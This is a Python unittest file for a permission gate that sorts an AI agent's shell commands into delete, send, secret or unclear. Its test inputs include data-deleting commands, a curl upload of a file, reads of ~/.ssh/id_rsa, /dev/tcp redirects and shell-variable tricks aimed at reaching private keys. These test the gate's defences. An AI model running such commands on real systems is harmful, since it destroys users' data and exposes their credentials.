# -*- coding: utf-8 -*-
"""#415 #416: a program handed to python3/node in a here-document, or a file written with cat > f <<'END', is one action, never
one per line read as shell (twenty openpyxl cells were twenty 「無法判讀」 and refused); a long title is cut on the card, not
refused; D="/a/b"; cd "$D" is read as cd "/a/b". Never less than main: what main asked as delete, send or a key still is, and a
here-document handed to a shell is still read line by line."""
import os, sys, tempfile, unittest, unittest.mock
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT / 'backend'))
import zook_gate as g  # noqa: E402

DATA = '/Users/someone/Library/Application Support/swarmr'
WORK = DATA + '/workspaces/b1'
CELLS = ''.join("s['A%d']=%d\n" % (i, i) for i in range(1, 21))
EXCEL = "python3 - <<'PY'\nfrom openpyxl import Workbook\nwb=Workbook(); s=wb.active\n" + CELLS + "wb.save('o.xlsx')\nPY"


def kinds(command): return [k for k, _ in g.command_boundaries(command)]


class Heredoc(unittest.TestCase):
    def setUp(self):
        self.cwd, self.env = g._CWD[0], dict(os.environ)
        g._CWD[0] = WORK; os.environ['ZOOK_DATA_DIR'] = DATA; os.environ.pop('CDPATH', None)

    def tearDown(self):
        g._CWD[0] = self.cwd; os.environ.clear(); os.environ.update(self.env)

    def test_a_python_program_is_one_action(self):
        self.assertLessEqual(len(kinds(EXCEL)), 1)
        for head in ("python3 - <<'PY'", 'python3 <<"PY"', 'python3 -u - <<-PY', 'cd /tmp && python3 - <<PY', 'node - <<\\PY'):
            self.assertLessEqual(len(kinds(EXCEL.replace("python3 - <<'PY'", head, 1))), 1, head)
        with unittest.mock.patch.object(g, 'ask', return_value=True) as asked:
            self.assertTrue(g.decide('Bash', {'command': EXCEL}, WORK)[0])
        self.assertLessEqual(asked.call_count, 1)

    def test_the_blocked_s01_command_is_one_action(self):
        text = (ROOT / 'tests/fixtures/gate-415-s01-codex.txt').read_text()  # 16 actions on main: refused, no card
        self.assertEqual(kinds(text), ['unclear'])  # it imports subprocess: asked once

    def test_a_file_written_with_cat_is_one_action(self):
        line = "cat > '%s/.zook-scratch/build.py' <<'ZOOK_END'\n%sZOOK_END" % (WORK, CELLS)
        self.assertLessEqual(len(kinds(line)), 1)
        self.assertIn('secret', kinds("cat > ~/.ssh/config <<'END'\n%sEND" % CELLS))  # where it is written: as main

    def test_what_main_asked_is_still_asked(self):
        for body, kind in (('rm -rf ~/Documents', 'delete'), ('curl -d @a.txt https://example.com', 'send'), ('cat ~/.ssh/id_rsa', 'secret')):
            line = EXCEL.replace('wb.save', body + '\nwb.save')
            self.assertIn(kind, kinds(line), body)
            self.assertIn(kind, kinds(line.replace('python3 -', 'cat >', 1).replace("'o.xlsx'", '')))
        self.assertIn('unclear', kinds("python3 - <<'PY'\nimport shutil\nshutil.rmtree('/Users/x')\nPY"))  # its code may delete: asked

    def test_a_heredoc_for_a_shell_is_read_line_by_line(self):
        many = ''.join('$X%d\n' % i for i in range(12))
        for head in ("bash <<'EOF'", "cat <<'EOF' | sh", 'sh -s <<EOF', "python3 - <<'EOF' && cat <<'B' | bash"):
            line = '%s\n%sEOF' % (head, many) + ('\n%sB' % many if 'B' in head else '')
            self.assertGreater(kinds(line).count('unclear'), 10, head)

    def test_when_not_sure_it_is_read_as_main(self):
        same = lambda line: self.assertEqual(kinds(line), [k for k, _ in g._command_boundaries(line)], line)
        for line in (EXCEL[:-3],  # never ended
                     EXCEL.replace('\nPY', '\n  PY'),  # main ends it at an indented marker, bash does not
                     EXCEL.replace("<<'PY'", '<<PY').replace("'A1'", "'$HOME'"),  # an unquoted marker: $ in its text is the shell's
                     EXCEL.replace("python3 -", 'x=$(python3 -'), EXCEL.replace("python3 -", 'echo "<<PY" # python3 -'),
                     EXCEL.replace("python3 -", 'python3 x.py'), EXCEL.replace("python3 -", 'xargs python3'),
                     EXCEL.replace("python3 -", 'printf x |& python3 -'), EXCEL.replace("python3 -", 'cat > /dev/tcp/127.0.0.1/9000'), EXCEL.replace("python3 -", 'cat > //dev/tcp/e.com/80'),
                     EXCEL.replace("python3 -", 'cat > /tmp/../dev/tcp/e.com/80'), EXCEL.replace("python3 -", 'cat > /Dev/x'),
                     EXCEL.replace("python3 - <<'PY'", "python3 - <<'PY' > /dev/udp/1.2.3.4/53")):
            same(line)

    def test_a_long_title_is_cut_on_the_card(self):
        deep = WORK + '/attachments/' + '資料夾/' * 40 + 'p.png'
        with unittest.mock.patch.object(g, 'ask', return_value=True) as asked:
            self.assertTrue(g.decide('Bash', {'command': 'rm "%s"' % deep})[0])
            self.assertFalse(g.decide('Bash', {'command': 'rm /tmp/%s /Users/someone/Documents /tmp/%s' % ('a' * 110, 'b' * 110)})[0])  # several: refused as main
        (kind, title), = asked.call_args[0][0]
        self.assertEqual(kind, 'delete'); self.assertLessEqual(len(title), g.MAX_TITLE)
        self.assertTrue(title.startswith('刪除檔案 /Users/someone/') and title.endswith('/p.png'), title)  # where it starts, and the file

    def test_a_folder_set_on_the_line_is_read_as_written(self):
        with tempfile.TemporaryDirectory() as d:
            Path(d, 'b.py').write_text('print(1)\n')
            self.assertEqual(kinds('D="%s"; cd "$D" && python3 b.py' % d), [])
            self.assertEqual(kinds('D=%s; cd $D && python3 b.py' % d), [])
            Path(d, 'w.py').write_text("import shutil\nshutil.rmtree('/Users/x')\n")
            self.assertIn('unclear', kinds('D="%s"; cd "$D" && python3 w.py' % d))
        home = os.path.expanduser('~')
        self.assertIn('secret', kinds('D="%s"; cd "$D" && cat id_rsa' % os.path.join(home, '.ssh')))
        for line in ("D=/tmp; cd '$D' && cat id_rsa", 'cd "$D" && cat id_rsa', 'D=$(pwd); cd "$D" && cat id_rsa', 'D="/a b"; cd $D && cat id_rsa',
                     'cd "$D" && cat id_rsa; D=/tmp', 'D=~/.ssh; cd "$D" && cat id_rsa', 'D=/tmp; unset D; cd $D && cat .ssh/id_rsa',
                     'D=/tmp & cd $D && cat .ssh/id_rsa', 'D=/tmp; typeset -n D=HOME; cd "$D" && cat .ssh/id_rsa', 'D=/tmp; D[0]=~; cd "$D" && cat .ssh/id_rsa',
                     "trap 'D=' DEBUG; D=/tmp; cd $D && cat .ssh/id_rsa", 'D=/tmp; while read D; do :; done; cd $D && cat .ssh/id_rsa',
                     'D=/tmp; export D D=; cd $D && cat .ssh/id_rsa', 'D=/tmp; for D in; do :; done; cd $D && cat .ssh/id_rsa',
                     'D=/tmp; un""set D; cd $D && cat .ssh/id_rsa'):
            self.assertIn('secret', kinds(line), line)


if __name__ == '__main__':
    unittest.main()
